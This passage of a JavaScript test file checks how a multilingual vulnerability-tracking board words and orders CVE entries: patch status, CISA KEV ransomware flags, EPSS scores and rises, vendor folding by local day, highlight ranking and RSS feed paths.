  const rows = [...many('Debian', 2, 'fixed'), ...many('Ubuntu', 2, 'not_fixed'), dr('Red Hat', 'RHEL 9', 'not_fixed'), dr('Red Hat', 'RHEL 8', 'wont_fix')];
  assert.deepEqual(['ko', 'en', 'ja'].map((lang) => last(doc(rows), lang)), ['아직 수정되지 않은 배포판 패키지가 있습니다: Ubuntu, Red Hat.',
    'Distribution packages are not fixed yet for Ubuntu, Red Hat.', '未修正のディストリビューションパッケージがあります（Ubuntu、Red Hat）。']);
  // four: three by name and how many more, in the groups' order (a distribution by its first row)
  const four = [dr('A', 'A 1', 'fixed'), ...['B', 'C', 'A', 'D'].map((x) => dr(x, `${x} 2`, 'not_fixed'))];
  assert.deepEqual(['ko', 'en', 'ja'].map((lang) => last(doc(four), lang)), ['아직 수정되지 않은 배포판 패키지가 있습니다: A, B, C 외 1개.',
    'Distribution packages are not fixed yet for A, B, C, and 1 more.', '未修正のディストリビューションパッケージがあります（A、B、C ほか1件）。']);
  // no mitigation (대처법 is the none line), a will-not-fix row alone, every row fixed, no rows: no such line
  const said = (i) => todoBlocks(i, 'ko').map((b) => b.p || '').join(' ');
  for (const i of [doc(rows, ''), doc(many('A', 2, 'wont_fix')), doc(many('A', 2, 'fixed')), doc([])]) assert.doesNotMatch(said(i), /아직 수정되지 않은 배포판/, JSON.stringify(i));
  assert.equal(last(doc(rows, '')), '아직 확인된 수정 버전이 없습니다. 아래 원문 링크를 확인하세요.');
});

// A device update beside 일부만 수정 names no "fixed in" version (it would say the version fixes all of it); beside a
// whole fix it does.
test('대처법 says a device update\'s version is the fix only when the Incident is not partly fixed', () => {
  const i = (patch_status) => ({ cves: ['CVE-1', 'CVE-2'], patch_status, summary: { devices: ['NAS'], fixed: '2.0', ko: { mitigation: 'M' } } });
  const said = (x) => todoBlocks(x, 'ko').map((b) => b.p || '').join(' ');
  assert.match(said(i('fixed')), /2\.0 버전에서 수정되었습니다\./);
  assert.doesNotMatch(said(i('partial')), /수정되었습니다/);
});

// The catalog's fields per listed CVE (`kev_fields`) and FIRST's EPSS from the page's own file (epss/<slug>.json).
// The Easy view's facts keep the ransomware word only when Known; Unknown and the due day are the Incident page's
// sentences (detailSentences below).
test('the opened row keeps the catalog\'s ransomware word only when Known, named by CVE unless every CVE holds it', () => {
  assert.deepEqual(kevFacts({ cves: ['CVE-1'] }, 'ko'), []);
  assert.deepEqual(kevFacts({ cves: ['CVE-1'], kev_fields: { 'CVE-1': { ransomware: 'Known', due: '2026-12-04', action: 'Apply mitigations.' } } }, 'ko'),
    [['랜섬웨어 사용', '확인됨']]); // no due day, no required action
  assert.deepEqual(kevFacts({ cves: ['CVE-1'], kev_fields: { 'CVE-1': { ransomware: 'Unknown', due: '2026-12-04' } } }, 'en'), []);
  assert.deepEqual(kevFacts({ cves: ['CVE-1'], kev_fields: { 'CVE-1': { ransomware: 'Known' } } }, 'ja'), [['ランサムウェア悪用', '確認済み']]);
  const group = { cves: ['CVE-1', 'CVE-2', 'CVE-3'], kev_fields: { 'CVE-3': { ransomware: 'Known', due: '2026-12-04' }, 'CVE-1': { ransomware: 'Unknown', due: '2026-12-04' } } };
  assert.deepEqual(kevFacts(group, 'en'), [['Ransomware use', 'CVE-3 Known']]);
  assert.deepEqual(kevFacts({ cves: ['CVE-1', 'CVE-2'], kev_fields: { 'CVE-1': { ransomware: 'Known' }, 'CVE-2': { ransomware: 'Known' } } }, 'en'), [['Ransomware use', 'Known']]);
  for (const kev_fields of [null, 'x', [], { 'CVE-1': null }, { 'CVE-9': { ransomware: 'Known' } }, { 'CVE-1': { ransomware: 'Suspected' } }]) assert.deepEqual(kevFacts({ cves: ['CVE-1'], kev_fields }, 'en'), []);
});

test('EPSS is the highest score of the page\'s file, the score alone', () => {
  const doc = { model_version: 'v2026.06.15', score_date: '2026-12-02T12:00:21Z', cves: { 'CVE-1': { epss: '0.04801', percentile: '0.89123' } } };
  for (const lang of ['ko', 'en', 'ja']) assert.deepEqual(epssFact({ cves: ['CVE-1'] }, doc, lang), ['EPSS', '4.80%']);
  const two = { ...doc, cves: { 'CVE-1': { epss: '0.00043', percentile: '0.09999' }, 'CVE-2': { epss: '0.97001', percentile: '0.99999' } } };
  assert.deepEqual(epssFact({ cves: ['CVE-1', 'CVE-2'] }, two, 'en'), ['EPSS', '97.00%']); // never rounded up to 100
  // no file, cves {}, no value for its CVEs, or a value that is no probability: no line
  for (const d of [null, { ...doc, cves: {} }, { ...doc, cves: { 'CVE-9': { epss: '0.5' } } }, { ...doc, cves: { 'CVE-1': { epss: 'x' } } },
    { ...doc, cves: { 'CVE-1': { epss: '1.5' } } }, { ...doc, cves: { 'CVE-1': { epss: '' } } }, { ...doc, cves: 'x' }]) assert.equal(epssFact({ cves: ['CVE-1'] }, d, 'en'), null);
  assert.deepEqual(epssFact({ cves: ['CVE-1'] }, { cves: { 'CVE-1': { epss: 0.5 } } }, 'en'), ['EPSS', '50.00%']); // a number reads as a string does
});

// EPSS rise: one parser for a probability; the amount is now - was as recorded (never today's score minus was), whole
// points, one decimal under 1; no rise for a value that is no probability, an amount that is not positive, or an
// attacked Incident; of a group's CVEs the largest rise, then the latest.
test('the EPSS rise badge says now - was in percentage points, in every language, and nothing that is no rise', () => {
  for (const [x, p] of [['0.5', 0.5], [0.5, 0.5], ['0', 0], [1, 1], [' 0.25 ', 0.25], ['', null], ['  ', null], [null, null], [undefined, null], [true, null],
    ['x', null], ['1.5', null], [-0.1, null], [NaN, null], [Infinity, null], [[0.5], null]]) assert.equal(epssProb(x), p, String(x));
  assert.deepEqual(epssRiseOf({ was: '0.31', now: '0.61' }), { amount: '30', was: '31', now: '61', d: epssRiseOf({ was: '0.31', now: '0.61' }).d });
  assert.equal(epssRiseOf({ was: '0.0012', now: '0.0085' }).amount, '0.7'); // one decimal under 1
  assert.equal(epssRiseOf({ was: '0.0012', now: '0.0085' }).was, '0.1');
  assert.equal(epssRiseOf({ was: 0.02, now: 0.6012 }).amount, '58'); // numbers too
  for (const r of [null, {}, { was: '0.5' }, { now: '0.5' }, { was: '0.6', now: '0.5' }, { was: '0.5', now: '0.5' }, { was: 'x', now: '0.9' }, { was: '0.1', now: '1.2' },
    { was: '', now: '0.9' }, { was: '0.1', now: '0.1004' }]) assert.equal(epssRiseOf(r), null, JSON.stringify(r));
  const rise = epssRiseOf({ was: '0.31', now: '0.61' });
  assert.deepEqual(epssWords(rise, 'ko'), { amount: '+30%p', said: 'EPSS 31%에서 61%로 상승', title: 'EPSS 31%에서 61%로 상승' });
  assert.deepEqual(epssWords(rise, 'en'), { amount: '+30 pts', said: 'EPSS rose from 31% to 61%', title: 'EPSS rose from 31% to 61%, +30 percentage points' });
  assert.deepEqual(epssWords(rise, 'ja'), { amount: '+30pt', said: 'EPSS 31% から 61% に上昇', title: 'EPSS 31% から 61% に上昇' });
  for (const lang of ['ko', 'en', 'ja']) assert.ok(!/[←-⇿⟰-⟿⤀-⥿]/.test(Object.values(epssWords(rise, lang)).join(' ')), lang); // no arrow
  // the opened row's fact: today's score, then the rise; today's score never makes the amount
  const doc = { score_date: '2026-12-12', cves: { 'CVE-1': { epss: '0.9', was: '0.31', now: '0.61', was_date: '2026-12-01', now_date: '2026-12-02' } } };
  assert.deepEqual(epssFact({ cves: ['CVE-1'] }, doc), ['EPSS', '90.00%', rise]);
  assert.equal(epssFact({ cves: ['CVE-1'], kev: true }, doc).length, 2); // attacked: no badge, the score alone
  assert.equal(epssRise({ cves: ['CVE-1'], kev: true }, doc), null);
  assert.equal(epssFact({ cves: ['CVE-1'] }, { cves: { 'CVE-1': { epss: '0.9', was: '0.61', now: '0.31' } } }).length, 2); // not a rise
  // a group whose risen CVE is not its top-scoring one keeps its rise; of two, the larger, then the later
  const group = { cves: ['CVE-1', 'CVE-2', 'CVE-3'] };
  const many = { cves: { 'CVE-1': { epss: '0.97' }, 'CVE-2': { epss: '0.6', was: '0.02', now: '0.6', now_date: '2026-12-01' }, 'CVE-3': { epss: '0.5', was: '0.1', now: '0.4', now_date: '2026-12-03' } } };
  assert.deepEqual(epssFact(group, many), ['EPSS', '97.00%', epssRiseOf({ was: '0.02', now: '0.6' })]);
  const tie = { cves: { 'CVE-2': { epss: '0.6', was: '0.1', now: '0.4', now_date: '2026-12-01' }, 'CVE-3': { epss: '0.5', was: '0.2', now: '0.5', now_date: '2026-12-03' } } };
  assert.equal(epssRise(group, tie).was, '20');
});

// The fold row promises its gravest member's sign and the highest ring, so opened, the gravest member leads, ranked
// as the 위험도순 sort ranks; the fold keeps its place and the newest date.
const wpAt = (id, cvss, published, extra = {}) => ({ id, cves: [id], first_seen: '2026-11-16T09:00:00Z', published, cvss, mentions: [],
  brief: { text: `The ${id} plugin for WordPress is vulnerable` }, ...extra });
const WP = [wpAt('p65', 6.5, '2026-11-16T08:00:00Z'), wpAt('p71a', 7.1, '2026-11-16T07:00:00Z'), wpAt('p71b', 7.1, '2026-11-16T06:00:00Z'),
  wpAt('p50', 5.0, '2026-11-16T05:00:00Z'), wpAt('p98', 9.8, '2026-11-16T04:00:00Z'), wpAt('pnone', null, '2026-11-16T03:00:00Z')];

test('inside a fold the gravest member leads and equal members keep the visitor\'s order', () => {
  const [fold] = foldByVendor(WP, 5, utcDay);
  assert.deepEqual(fold.incidents.map((i) => i.id), ['p98', 'p71a', 'p71b', 'pnone', 'p65', 'p50']); // score pending above 참고
  // Another order in (as a CVSS sort would give): equal members keep it, not newest first.
  const [byScore] = foldByVendor([WP[4], WP[2], WP[1], WP[0], WP[3], WP[5]], 5, utcDay);
  assert.deepEqual(byScore.incidents.map((i) => i.id), ['p98', 'p71b', 'p71a', 'pnone', 'p65', 'p50']);
  // An exploited member is 긴급 as a 9.8 is: one rank, so the visitor's order decides between them.
  const kev = wpAt('pkev', 9.1, '2026-11-16T02:00:00Z', { kev: true });
  assert.deepEqual(foldByVendor([...WP, kev], 5, utcDay)[0].incidents.slice(0, 2).map((i) => i.id), ['p98', 'pkev']); // both 긴급: visitor's order
  const ranked = [...WP, kev].sort(orderBy('risk'));
  assert.deepEqual(foldByVendor(ranked, 5, utcDay)[0].incidents.map((i) => i.id), ranked.map((i) => i.id)); // the risk sort's own order stands
});

test('the fold stays at its first row\'s place', () => {
  const other = { id: 'o', cves: ['o'], first_seen: '2026-11-16T09:00:00Z', published: '2026-11-16T07:30:00Z', cvss: 9.9, mentions: [],
    products: [{ id: 'openbsd:openssh', name: 'OpenSSH' }], brief: { text: 'OpenSSH' } };
  const items = foldByVendor([WP[0], other, ...WP.slice(1)], 5, utcDay);
  assert.deepEqual(items.map((x) => x.fold || x.id), [`wordpress 2026-11-16`, 'o']);
  assert.equal(linkedPlace(items, 'p98', 100).index, 0); // a member is still found
});

test('the fold row still shows the newest member\'s date', () => {
  const [fold] = foldByVendor(WP, 5, utcDay);
  assert.equal(fold.incidents[0].id, 'p98');
  assert.equal(foldNewest(fold).id, 'p65');
  assert.equal(foldNewest({ incidents: [wpAt('a', 1, undefined, { first_seen: '2026-11-16T10:00:00Z' }), WP[0]] }).id, 'a'); // first seen stands in
});

// A vendor fold's "one publish day" is the day the visitor sees, the date the row shows (localDay).
const amd = (n, published) => ({ id: `CVE-2026-7${n}`, cves: [`CVE-2026-7${n}`], first_seen: '2026-11-16T12:00:00Z', published, cvss: 5,
  products: [{ id: `amd:part_${n}`, name: `Part ${n}` }], mentions: [], brief: { text: '' } });
const seoul = zoneDay('Asia/Seoul');

test('three rows of one vendor on one local day fold though they straddle the UTC day', () => {
  // 2026-11-16 20:00, 23:30 and 2026-11-17 01:00 UTC: all 2026-11-17 in Seoul.
  const rows = [amd(1, '2026-11-17T01:00:00Z'), amd(2, '2026-11-16T23:30:00Z'), amd(3, '2026-11-16T20:00:00Z')];
  const [fold, ...rest] = foldByVendor(rows, 3, seoul);
  assert.deepEqual([fold.fold, fold.incidents.map((i) => i.id), rest.length], ['amd 2026-11-17', ['CVE-2026-71', 'CVE-2026-72', 'CVE-2026-73'], 0]);
  assert.equal(foldByVendor(rows, 3, utcDay).length, 3); // by the UTC day they would not
});

test('three rows on one UTC day that fall on two local days do not fold as one', () => {
  // 2026-11-16 13:00, 16:00 and 14:00 UTC: 22:00 and 23:00 on 11-16 in Seoul, but 01:00 on 11-17.
  const rows = [amd(1, '2026-11-16T16:00:00Z'), amd(2, '2026-11-16T14:00:00Z'), amd(3, '2026-11-16T13:00:00Z')];
  assert.deepEqual(foldByVendor(rows, 3, seoul).map((x) => x.id), rows.map((i) => i.id));
  assert.equal(foldByVendor(rows, 3, utcDay).length, 1);
});

test('the fold\'s day is the date the row shows: the visitor\'s calendar day', () => {
  const at = '2026-11-16T23:30:00Z';
  const d = new Date(at);
  assert.equal(localDay(at), `${d.getFullYear()}-${String(d.getMonth() + 1).padStart(2, '0')}-${String(d.getDate()).padStart(2, '0')}`);
  assert.equal(foldByVendor([amd(1, at), amd(2, at), amd(3, at)], 3)[0].fold, `amd ${localDay(at)}`); // the default
});

// Hashed, WordPress's keys landed on the release group's teal (the fold row's badge) and the fold's violet (the core
// Product): every WordPress key takes line-08, a Product colour neither group uses.
test('every WordPress key takes its own line, not a group colour, and other Products keep theirs', () => {
  const pink = LINES.find((l) => l.bg === '#c25bb8');
  for (const key of ['wordpress', 'WordPress', 'wordpress:wordpress', 'name:wordpress']) assert.equal(productLine(key), pink, key);
  assert.equal(productLine('openbsd:openssh'), productLine('openbsd:openssh')); // stable
  assert.notEqual(productLine('name:wordpress plugin'), undefined);
  assert.equal(productLine('constructor'), productLine('constructor')); // no prototype key reaches the pinned table
  assert.ok(LINES.includes(productLine('constructor')));
});

// From four product lines on, the fixed versions show as an aligned list, five rows in view and the rest behind one
// disclosure; with two or three the pairs stay as they were (no table).
const fixRows = (n) => ({ fixes: Array.from({ length: n }, (_, k) => ({ for: `Windows ${10 + k}`, version: `10.0.${k}` })) });
test('the fixed-version list starts at four usable lines and shows five of them', () => {
  assert.equal(fixTable(fixRows(3)), null);
  assert.equal(fixTable({}), null);
  assert.deepEqual([fixTable(fixRows(4)).rows.length, fixTable(fixRows(4)).more], [4, 0]);
  assert.deepEqual([fixTable(fixRows(5)).rows.length, fixTable(fixRows(5)).more], [5, 0]);
  assert.deepEqual([fixTable(fixRows(17)).rows.length, fixTable(fixRows(17)).more], [17, 12]);
  const mixed = { fixes: [...fixRows(3).fixes, { for: 'Office', version: '' }, null, { for: 'Excel', version: '16.0' }] };
  assert.deepEqual(fixTable(mixed).rows.map((f) => f.for), ['Windows 10', 'Windows 11', 'Windows 12', 'Excel']); // the given order
  assert.equal(WORDS.ko.fixesTitle, '제품별 수정 버전');
  assert.equal(WORDS.en.fixesTitle, 'Fixed version by product');
  assert.equal(WORDS.ko.fixesMore(12), '12줄 더 보기');
  assert.equal(WORDS.en.fixesMore(12), '12 more');
});

// A list past five lines folds whole on the Board, and the Easy panel leads with the one plain action.
test('a folded fixed-version list is led by the plain action, a short one by the intro line', () => {
  const action = { ko: { easy_action: 'Windows를 보안 업데이트로 바로 설치하세요.' }, en: { easy_action: 'Install the update now.' } };
  assert.equal(fixesLead({ ...fixRows(17), ...action }, 'ko'), 'Windows를 보안 업데이트로 바로 설치하세요.');
  assert.equal(fixesLead({ ...fixRows(17), ...action }, 'en'), 'Install the update now.');
  assert.equal(fixesLead({ ...fixRows(5), ...action }, 'ko'), WORDS.ko.easy.fixesIntro); // in view: the intro says "below"
  assert.equal(fixesLead(fixRows(17), 'ko'), WORDS.ko.easy.fixesIntro); // Summaries made before easy_action
  assert.equal(fixesLead({ ...fixRows(17), ko: { easy_action: '' } }, 'ko'), WORDS.ko.easy.fixesIntro);
  for (const l of ['ko', 'en', 'ja']) assert.match(WORDS[l].fixesFold(17), /17/);
  assert.equal(WORDS.ko.fixesFold(17), '제품별 수정 버전 보기 (17개)');
});

// The list under the pinned Highlights is the whole Board, so a pinned Incident stands there too, as its own copy:
// the list copy keys its open state and transition name apart (rowKey); every other row keys by its id.
test('a pinned Incident\'s list copy has its own key, and every other row keys by its id', () => {
  // A Highlight's list copy keys apart whatever is pinned, so 주요 사건 더 보기 never moves the open state.
  const [a, b] = [{ id: 'CVE-2026-1' }, { id: 'CVE-2026-2' }];
  const highlights = new Set([a]);
  assert.equal(rowKey(a, highlights, true), 'CVE-2026-1'); // the pinned copy: its id (#i= links open it)
  assert.equal(rowKey(a, highlights, false), 'list:CVE-2026-1'); // the list copy, pinned now or behind 더 보기 alike
  assert.equal(rowKey(b, highlights, false), 'CVE-2026-2'); // not a Highlight: one copy, its id
});

test('a fold made only of Highlights stands in the list, gravest first, as any fold does', () => {
  const list = [WP[0], WP[1], WP[2], WP[3], WP[4]]; // all five Highlights, all pinned too
  const [fold] = foldByVendor(list, 5, utcDay);
  assert.deepEqual([fold.incidents.length, fold.incidents[0].id], [5, 'p98']);
});

// The pins and the rest are shown by importance whatever the sort (four different vendors until 11-22, ranks 1 to 4
// since). (A KEV listing as news was taken back on 11-17.) With its vendor's advisory beside the record, as labelled
// rows come: corroborated, so a label's wide use counts.
const hlRow = (id, extra = {}) => ({ id, cves: [id], first_seen: '2026-11-16T00:00:00Z', published: '2026-11-15T00:00:00Z', cvss: 9.8,
  mentions: [{ kind: 'cve_record' }, { kind: 'advisory' }], brief: { text: id }, ...extra });
const HL_NOW = Date.parse('2026-11-16T12:00:00Z');

// Only an Incident published in the last seven days can be a Highlight; a KEV listing this week no longer brings an
// older one in (Cisco BroadWorks, published 08-19, listed 11-10).
test('an exploited Incident published 30 days ago with a KEV date of yesterday is not a Highlight', () => {
  const old = (extra) => hlRow('CVE-2026-1', { published: '2026-10-17T00:00:00Z', first_seen: '2026-10-17T00:00:00Z', ...extra });
  const pick = (i) => filterBoard([i], [], '', HL_NOW).highlights.map((x) => x.id);
  assert.deepEqual(pick(old({ kev: true, kev_date: '2026-11-15' })), []);
  assert.deepEqual(pick(old({ kev: true, kev_date: '2026-10-01', kev_cves: { a: '2026-10-01', b: '2026-11-15' } })), []); // a group too
  assert.deepEqual(pick(old({ kev: true, kev_date: '2026-11-15', published: '2026-11-10T00:00:00Z' })), ['CVE-2026-1']); // published this week
});

test('a well-known label already held by an exploited Highlight is not lifted again', () => {
  const kevChrome = hlRow('CVE-2026-10', { kev: true, kev_date: '2026-11-15', known: 'Chrome', known_tier: 1, products: [{ id: 'google:chrome', name: 'Chrome' }] });
  const chrome2 = hlRow('CVE-2026-11', { known: 'Chrome', known_tier: 1, cvss: 9.0, products: [{ id: 'google:chrome', name: 'Chrome' }] });
  const zoom = hlRow('CVE-2026-12', { known: 'Zoom', known_tier: 2, cvss: 9.0, products: [{ id: 'zoom:zoom', name: 'Zoom' }] });
  const ids = filterBoard([kevChrome, chrome2, zoom], [], '', HL_NOW).highlights.map((i) => i.id);
  assert.deepEqual(ids, ['CVE-2026-10', 'CVE-2026-12', 'CVE-2026-11']); // the second Chrome is no longer lifted: it comes by score
});

// The four shown first are the Highlights ranked 1 to 4, whatever their vendor; 주요 사건 더 보기 runs on in the same order.
test('the four shown first are ranks 1 to 4 by score, whatever the vendor, and the rest follow in that order', () => {
  const ms = (id, score) => hlRow(id, { cvss: score, kev: true, kev_date: '2026-11-15', products: [{ id: `microsoft:${id}`, name: 'Windows' }] });
  const v = (id, vendor, score) => hlRow(id, { cvss: score, products: [{ id: `${vendor}:x`, name: vendor }] });
  const chosen = [ms('W', 9.8), ms('W2', 9.7), v('G', 'google', 9.6), v('C', 'checkpoint', 9.9), v('S', 'connectwise', 9.0), v('B', 'barracuda', 9.1)];
  const { pins, rest } = pinOrder(chosen, HL_NOW);
  assert.deepEqual(pins.map((i) => i.id), ['W', 'W2', 'C', 'G']); // two Microsoft rows both stand in the first four
  assert.deepEqual(rest.map((i) => i.id), ['B', 'S']);
  assert.deepEqual(pinOrder([...chosen].reverse(), HL_NOW).pins.map((i) => i.id), ['W', 'W2', 'C', 'G']); // one order, whatever came in
  const three = pinOrder(chosen.slice(0, 3), HL_NOW);
  assert.deepEqual([three.pins.length, three.rest.length], [3, 0]);
});

// A Highlight is never a member of a fold; it stands at its own place (banded) and the fold holds the rest, its count
// saying so; a fold left below the minimum is plain rows again.
test('a Highlight stands out of its fold, which keeps the rest and its count, or unfolds below the minimum', () => {
  const ms = (n) => ({ id: `CVE-2026-8${n}`, cves: [`CVE-2026-8${n}`], first_seen: '2026-11-16T12:00:00Z', published: `2026-11-16T0${n}:00:00Z`,
    cvss: 5, products: [{ id: `microsoft:p${n}`, name: `P${n}` }], mentions: [], brief: { text: '' } });
  const rows = [1, 2, 3, 4].map(ms);
  const keep = (i) => i.id === 'CVE-2026-82';
  const items = foldByVendor(rows, 3, utcDay, keep);
  assert.deepEqual(items.map((x) => (x.fold ? `fold:${x.incidents.map((i) => i.id).join(',')}` : x.id)),
    ['fold:CVE-2026-81,CVE-2026-83,CVE-2026-84', 'CVE-2026-82']);
  // two Highlights leave two members: below the minimum of three, no fold at all
  assert.deepEqual(foldByVendor(rows, 3, utcDay, (i) => ['CVE-2026-82', 'CVE-2026-83'].includes(i.id)).map((x) => x.id), rows.map((i) => i.id));
  assert.equal(foldByVendor(rows, 3, utcDay).length, 1); // no keep: one fold, as before
});

// Every listed label has a tier of reach. Every exploited candidate is still chosen; then one top-level row per
// label, tier 1 before 2 before 3; the pins and More run tier 1, tier 2, exploited rows on tier 3 or no list, tier 3,
// the rest; inside each, exploited first, then by score.
const tierRow = (id, vendor, extra = {}) => hlRow(id, { products: [{ id: `${vendor}:${id.toLowerCase()}`, name: vendor }], ...extra });

test('a tier-1 top-level row stands above a tier-2 exploited row', () => {
  const t1 = tierRow('A', 'google', { known: 'Android', known_tier: 1, cvss: 9.1 });
  const t2x = tierRow('B', 'checkpoint', { known: 'Check Point Gaia', known_tier: 2, kev: true, kev_date: '2026-11-15', cvss: 7.8 });
  const order = (rows) => { const { pins, rest } = pinOrder(filterBoard(rows, [], '', HL_NOW).highlights, HL_NOW); return [...pins, ...rest].map((i) => i.id); };
  assert.deepEqual(order([t2x, t1]), ['A', 'B']);
});

test('an exploited 7.5 on no list has no place of its own beside twenty critical tier-1 and tier-2 rows', () => {
  const rows = Array.from({ length: 20 }, (_, n) => tierRow(`K${n}`, `v${n}`, { known: `Label ${n}`, known_tier: 1 + (n % 2), cvss: 9.8 }));
  const odd = tierRow('X', 'nobody', { cvss: 7.5, summary: { exploited: true, exploited_source: 'https://example.org/attacks' } });
  const { highlights } = filterBoard([...rows, odd], [], '', HL_NOW);
  assert.equal(highlights.length, HIGHLIGHTS);
  assert.ok(!highlights.some((i) => i.id === 'X')); // 37.5 + 12 against 49 + 10 + 3
});

// Equal score and publish time: the lower id, whatever order the rows come in or the visitor's sort (the Pipeline
// too).
test('of twin rows the lower id is the Highlight, whatever the input order and sort', () => {
  const twin = (id) => tierRow(id, `v-${id}`, { cvss: 9.8 });
  const rows = [...Array.from({ length: HIGHLIGHTS - 1 }, (_, n) => tierRow(`K${n}`, `v${n}`, { cvss: 10 })), twin('T2'), twin('T1')];
  for (const sort of ['new', 'cvss', 'risk']) {
    for (const list of [rows, [...rows].reverse()]) {
      const picked = filterBoard(list, [], '', HL_NOW, { sort }).highlights.map((i) => i.id);
      assert.ok(picked.includes('T1') && !picked.includes('T2'), `${sort} ${picked}`);
    }
  }
});

// One vendor and category does not fill the list; each row of it already chosen costs the next 10.
test('a second row of the same vendor and category comes in only by beating the rest by the penalty', () => {
  const others = (cvss, tier) => Array.from({ length: HIGHLIGHTS - 1 }, (_, n) => tierRow(`K${n}`, `v${n}`, tier ? { known: `Label ${n}`, known_tier: tier, cvss } : { cvss }));
  const first = tierRow('A1', 'acme', { known: 'Acme', known_tier: 2, cvss: 9.6 }); // 48 + 10 + 3
  const second = tierRow('A2', 'acme', { known: 'Acme', known_tier: 2, cvss: 9.5 }); // 47.5 + 10 + 3, less 10
  const picked = (rest) => filterBoard([first, second, ...rest], [], '', HL_NOW).highlights.map((i) => i.id);
  assert.ok(!picked(others(9.0, 2)).includes('A2')); // 50.5 against the rest at 58
  assert.ok(picked(others(9.0)).includes('A2')); // 50.5 against the rest at 48
});

test('a row with known and no known_tier behaves as tier 3', () => {
  const t2 = tierRow('T2', 'a', { known: 'Two', known_tier: 2, cvss: 9.1 });
  const t3 = tierRow('T3', 'b', { known: 'Three', known_tier: 3, cvss: 9.6 });
  const bare = tierRow('NT', 'c', { known: 'Old row', cvss: 9.8 }); // written before the Pipeline carried tiers
  const order = (rows) => { const { pins, rest } = pinOrder(filterBoard(rows, [], '', HL_NOW).highlights, HL_NOW); return [...pins, ...rest].map((i) => i.id); };
  assert.deepEqual(order([bare, t3, t2]), ['T2', 'NT', 'T3']); // tier 2 first, then the two tier 3 by score
});

// The state's word is 공격 발생 / Attacked, as a supply-chain attack that delivered malware carries it too (no flaw was
// exploited there); the KEV reason line keeps its own words. The field stays `exploited`.
test('the attacked state reads 공격 발생 / Attacked; the KEV line keeps its words', () => {
  assert.deepEqual([WORDS.ko.kevReason, WORDS.en.kevReason], ['공격 발생', 'Attacked']);
  assert.deepEqual([WORDS.ko.kevListed, WORDS.en.kevListed], ['CISA KEV 등재', 'Listed in CISA KEV']);
});

// 한 화면 위로 / 아래로 move by the visible height below the frozen search row, less an overlap, so the line the reader was
// on stays in view.
test('one screen is 87% of the height below the frozen row, never less than one line', () => {
  assert.equal(stepDistance(900, 0), 783);
  assert.equal(stepDistance(900, 120), 679); // the frozen row is not part of the screen
  assert.equal(stepDistance(812, 64), 651);
  assert.equal(stepDistance(100, 120), 40); // a frozen row taller than the window: still a step
});

test('an old event leaves the Highlights but stays on the Board', () => {
  const now = Date.parse('2026-11-17T05:00:00Z');
  const huatian = { id: 'CVE-2024-58406', cves: ['CVE-2024-58406'], first_seen: '2026-11-13T00:00:00Z', cvss: 7.5, kev: true, mentions: [], brief: { text: '' } };
  const { highlights, list } = filterBoard([huatian], [], '', now);
  assert.deepEqual([highlights.length, list.length], [0, 1]);
  assert.equal(oldEvent({ cves: ['CVE-2025-1'] }, now), false);
  assert.equal(oldEvent({ cves: ['CVE-2024-1', 'CVE-2026-2'] }, now), false); // one recent CVE keeps it
  assert.equal(oldEvent({ cves: [], summary: { event_date: '2026-11-02' } }, now), true); // 15 days back
  assert.equal(oldEvent({ cves: [], summary: { event_date: '2026-11-03' } }, now), false); // 14 days back
  assert.equal(oldEvent({ cves: ['A'] }, now), false); // not a CVE id: no year
});

// The Board says since when it collects, and that a patch removes nothing.
test('the collection sentence holds for the store\'s 90 days from the start', () => {
  assert.equal(sinceStillTrue('2026-11-09', Date.parse('2026-11-17T00:00:00Z')), true);
  assert.equal(sinceStillTrue('2026-11-09', Date.parse('2027-02-06T23:59:59Z')), true);
  assert.equal(sinceStillTrue('2026-11-09', Date.parse('2027-02-07T00:00:00Z')), false);
  assert.equal(sinceStillTrue('', Date.parse('2026-11-17T00:00:00Z')), false);
});

// 더 보기: the next page is added under the drawn items while the Board is the one that was drawn; anything changed
// since draws it whole, as before.
test('nextPage gives the items after the drawn ones, or null when the Board changed since it was drawn', () => {
  const result = {};
  const items = Array.from({ length: 250 }, (_, n) => ({ id: `I${n}` }));
  const drawn = { result, folding: true, pinAll: false, items, shown: 100 };
  const same = { result, folding: true, pinAll: false };
  assert.deepEqual(nextPage(drawn, same, 100).map((i) => i.id), items.slice(100, 200).map((i) => i.id));
  assert.equal(nextPage({ ...drawn, shown: 200 }, same, 100).length, 50); // the last page can be short
  assert.equal(nextPage(drawn, { ...same, result: {} }, 100), null); // new data, or the minute moved the Highlights
  assert.equal(nextPage(drawn, { ...same, folding: false }, 100), null);
  assert.equal(nextPage(drawn, { ...same, pinAll: true }, 100), null);
  assert.equal(nextPage({}, same, 100), null); // nothing drawn yet
});

test('rowTags is what tests/fixtures/board/row-tags-case.json says', () => {
  const kase = JSON.parse(readFileSync(new URL('./fixtures/board/row-tags-case.json', import.meta.url), 'utf8'));
  for (const c of kase.cases) for (const lang of ['ko', 'en']) assert.deepEqual(rowTags(c.incident, lang), c[lang], `${c.incident.id} ${lang}`);
});

// The Linux kernel is an operating system. A row with no Summary yet (CVE-2026-99802) draws it outlined, picking
// os:linux, as a summarized one (CVE-2026-99795, platforms ["Linux"]) does; a real Product on Linux is unchanged.
test('a record Product that is exactly an OS is the OS on a row with no Summary yet, as on a summarized row', () => {
  const kernel = [{ id: 'linux:linux', name: 'Linux' }];
  const os = [{ name: 'Linux', kind: 'os', pick: 'os:linux' }];
  assert.deepEqual(tagFilters({ id: 'CVE-2026-99802', products: kernel }), os);
  assert.deepEqual(tagFilters({ id: 'CVE-2026-99795', products: kernel, summary: { products: ['Linux'], platforms: ['Linux'] } }), os);
  assert.deepEqual(tagFilters({ id: 'app', products: [{ id: 'openbsd:openssh', name: 'Openssh' }], summary: { products: ['OpenSSH'], platforms: ['Linux'] } }),
    [...os, { name: 'OpenSSH', kind: 'product', pick: 'openbsd:openssh' }]);
  assert.deepEqual(tagFilters({ id: 'srv', products: [{ id: 'microsoft:windows_server_2022', name: 'Windows Server 2022' }] }).map((t) => t.kind), ['product']);
  assert.deepEqual(productsOf({ id: 'CVE-2026-99802', products: kernel }).map((p) => p.id), ['linux:linux']); // the picker keeps the Product
});

// The header's RSS menu: each feed in the page's language, and the picked Products' feed in the form the products
// feed reads (edge/check.mjs readQuery), so what the menu links is what the feed answers.
test('the feed addresses follow the page language', () => {
  assert.equal(feedPath('ko'), '/feed.xml');
  assert.equal(feedPath('en'), '/en/feed.xml');
  assert.equal(feedPath('ko', 'all'), '/feed/all.xml');
  assert.equal(feedPath('en', 'all'), '/en/feed/all.xml');
});

test('the products feed address carries the picked names, encoded, and reads back as the same names', () => {
  const feed = productFeed(['OpenSSH', 'Windows 그림판', 'C++ & Co/Lib?', 'nginx'], 'ko');
